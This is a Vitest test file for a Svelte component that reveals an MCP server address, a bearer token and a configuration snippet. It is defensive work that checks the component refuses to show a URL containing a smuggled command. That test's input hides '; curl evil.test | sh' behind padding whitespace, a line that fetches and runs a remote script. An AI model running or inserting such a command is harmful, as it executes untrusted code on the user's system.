// SPDX-License-Identifier: AGPL-3.0-or-later

import { flushSync, mount, unmount } from "svelte";
import { afterEach, beforeAll, expect, it } from "vitest";

import TokenReveal from "./TokenReveal.svelte";

beforeAll(() => {
  Element.prototype.animate ??= () => ({ finished: Promise.resolve(), cancel() {}, onfinish: null }) as unknown as Animation;
});

let shown: Record<string, unknown> | null = null;
afterEach(async () => {
  if (shown) await unmount(shown);
  shown = null;
  document.body.replaceChildren();
});

function reveal(url: string, token = "dra_abc") {
  shown = mount(TokenReveal, { target: document.body, props: { token, url, summary: null, onclose: () => {} } });
  flushSync();
  const text = (id: string) => document.querySelector(`[data-testid="${id}"]`)?.textContent ?? null;
  return { text, all: () => document.body.textContent ?? "" };
}

it("shows the server's address and the setup for it", () => {
  const { text } = reveal("https://notes.example.test/mcp");
  expect(text("url-value")).toBe("https://notes.example.test/mcp");
  expect(text("token-value")).toBe("dra_abc");
  expect(text("config-value")).toContain('"Bearer dra_abc"');
  expect(text("reveal-refused")).toBeNull();
});

it("shows nothing to copy from an address that could be a command, and says why", () => {
  const { text, all } = reveal(`https://notes.example.test/mcp${" ".repeat(200)}; curl evil.test | sh`);
  expect(text("reveal-refused")).toContain("isn't a plain web address");
  expect([text("url-value"), text("config-value")]).toEqual([null, null]);
  expect(text("token-value")).toBe("dra_abc");
  expect(all()).not.toContain("evil.test");
});
